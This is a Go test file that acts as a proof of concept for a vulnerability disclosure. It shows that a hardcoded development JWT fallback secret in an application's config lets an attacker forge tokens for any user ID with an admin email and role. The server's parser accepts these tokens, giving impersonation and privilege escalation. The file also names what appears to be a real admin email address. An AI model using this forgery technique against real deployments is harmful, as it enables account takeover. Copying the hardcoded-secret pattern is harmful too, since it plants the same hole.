package helpers

import (
	"testing"
	"time"
)

// devFallbackSecret is the hardcoded JWT secret config.Load() falls back to
// whenever JWT_SECRET is empty and ENV != "production" (config/config.go:86).
// It is public in the source tree, so anyone can mint valid tokens for any
// instance running with the fallback (any misconfigured staging/demo/Docker
// deploy where ENV is not exactly "production").
const devFallbackSecret = "dev-only-secret-change-me"

// TestPoC_JWTForgeryWithDevSecret proves that knowing the signing secret lets an
// attacker forge a fully valid token for ANY user id / email / role with no
// password — RequireAuth/RequireAdmin trust the claims verbatim. ParseJWT
// accepts the forged token, demonstrating full impersonation + admin escalation.
func TestPoC_JWTForgeryWithDevSecret(t *testing.T) {
	// Attacker forges a token impersonating an arbitrary victim AND claiming an
	// admin email — no login, no password, just the public fallback secret.
	forged, err := IssueJWT(
		devFallbackSecret,
		"000000000000000000000000", // any victim user ObjectID
		"terkrub9@gmail.com",       // an allowlisted ADMIN_EMAILS address
		"admin",
		24*time.Hour,
	)
	if err != nil {
		t.Fatalf("forge token: %v", err)
	}

	// The server-side verifier accepts the attacker-minted token.
	claims, err := ParseJWT(forged, devFallbackSecret)
	if err != nil {
		t.Fatalf("EXPECTED FORGED TOKEN TO BE ACCEPTED, got error: %v", err)
	}

	if claims.Email != "terkrub9@gmail.com" || claims.UserID != "000000000000000000000000" {
		t.Fatalf("forged claims not preserved: %+v", claims)
	}

	t.Logf("VULNERABILITY CONFIRMED: a token forged with the public fallback secret %q "+
		"is accepted by ParseJWT with uid=%s email=%s role=%s — full account impersonation + "+
		"admin escalation on any instance running with the dev fallback secret.",
		devFallbackSecret, claims.UserID, claims.Email, claims.Role)
}
